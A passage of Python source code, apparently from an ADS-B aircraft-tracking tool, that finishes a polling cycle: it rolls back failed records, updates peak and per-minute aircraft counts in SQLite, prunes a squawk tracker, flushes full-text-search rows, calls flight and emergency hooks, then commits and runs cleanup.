                    aircraft_icao=ac["hex"],
                    click_route="watchlist",
                    track_url=_build_track_url(
                        ac["hex"],
                        receiver.get("track_link_provider") or "airplanes_live",
                    ),
                    extra_line=_watchlist_route_line(config, ac.get("callsign")),
                )
        except Exception as e:
            conn.execute("ROLLBACK TO poll_aircraft")
            all_count, mil_count, watch_count = counts
            if point is not None and stored_points and stored_points[-1] is point:
                stored_points.pop()
            _log_skipped_record(raw, e)
        finally:
            conn.execute("RELEASE poll_aircraft")

    # Peak simultaneous record (Wave 3) — check once per poll
    if all_count > 0:
        # No specific aircraft "wins" this; we use the count as the value and
        # leave icao/callsign blank. The callsign field gets a descriptive label.
        sentinel_ac = {"hex": "", "callsign": f"{all_count} aircraft", "aircraft_type": ""}
        _update_record(conn, "peak_simultaneous_ever", all_count, "gt",
                       sentinel_ac, now)

    # v2.87.0: per-minute concurrent rollup. One row per 60-second
    # bucket; on conflict we keep the larger count via CASE WHEN, so
    # if poll cadence is sub-60s we record the peak instant within
    # the minute rather than just the last sub-poll's count. This is
    # the same data the Stats peak_simultaneous and average_concurrent
    # cards used to derive by GROUP BY-ing all_sightings every render
    # — moving it to a precomputed rollup makes those queries
    # near-instant. all_count is the number of distinct aircraft we
    # processed in this poll (one row per ICAO inserted into
    # all_sightings above).
    if all_count > 0:
        minute_bucket = (now // 60) * 60
        conn.execute("""
            INSERT INTO concurrent_minute(minute_bucket, count)
            VALUES (?, ?)
            ON CONFLICT(minute_bucket) DO UPDATE SET
                count = CASE
                    WHEN excluded.count > count THEN excluded.count
                    ELSE count
                END
        """, (minute_bucket, all_count))

    # v2.48.0: prune the per-ICAO squawk tracker to what's currently
    # visible. Stops it growing without bound across long-running
    # installs. An aircraft that drops off then reappears with an
    # emergency code will fire a fresh notification — which is the
    # right behavior (we treat "gone for a poll" the same as "new").
    visible_hexes = {
        clean_icao_hex(raw.get("hex")).lower()
        for raw in raw_list
        if isinstance(raw, dict) and raw.get("hex")
    }
    for icao in list(_last_squawk_by_icao.keys()):
        if icao.lower() not in visible_hexes:
            del _last_squawk_by_icao[icao]

    # v2.51.0 Flavor C: cycle-end FTS5 flush. The UPSERT loop above
    # marked rows fts_dirty=1 whenever an FTS-indexed field changed
    # (callsign, type, country, etc.). Steady-state sightings — same
    # aircraft seen again with same callsign — leave fts_dirty unchanged
    # so this flush is bounded to genuinely-changed rows.
    #
    # The protocol:
    #   1. Delete any FTS5 rows for currently-dirty seen_aircraft rows.
    #      Idempotent — harmless if FTS row didn't exist (e.g. brand-new
    #      ICAO not yet in FTS).
    #   2. Insert fresh FTS5 rows from the dirty seen_aircraft rows.
    #   3. Clear the fts_dirty flag.
    # All inside the surrounding transaction so a crash leaves dirty
    # rows still flagged for retry on the next cycle.
    _flush_dirty_to_fts(conn)

    # v3.4.184: the takeoffs, landings and touch-and-goes this poll completes
    # (airport_events.py). Same transaction; never raises.
    airport_events.on_poll(conn, config, stored_points, now)
    # v3.4.210: each aircraft's flight carries on, or its next one starts
    # (flights.py). Same transaction; never raises.
    flights.on_poll(conn, stored_points, now)
    # v3.4.211: the planes on an emergency squawk (emergencies.py). The same.
    emergencies.on_poll(conn, [(icao, _last_squawk_by_icao.get(icao, ""), callsign, altitude)
                               for icao, callsign, _, _, altitude in stored_points], now)

    conn.commit()
    conn.close()

    logger.info(f"Stored {all_count} total, {mil_count} military, {watch_count} watchlist")

    # Cleanup
    run_due_cleanup(db_path, config["retention"])
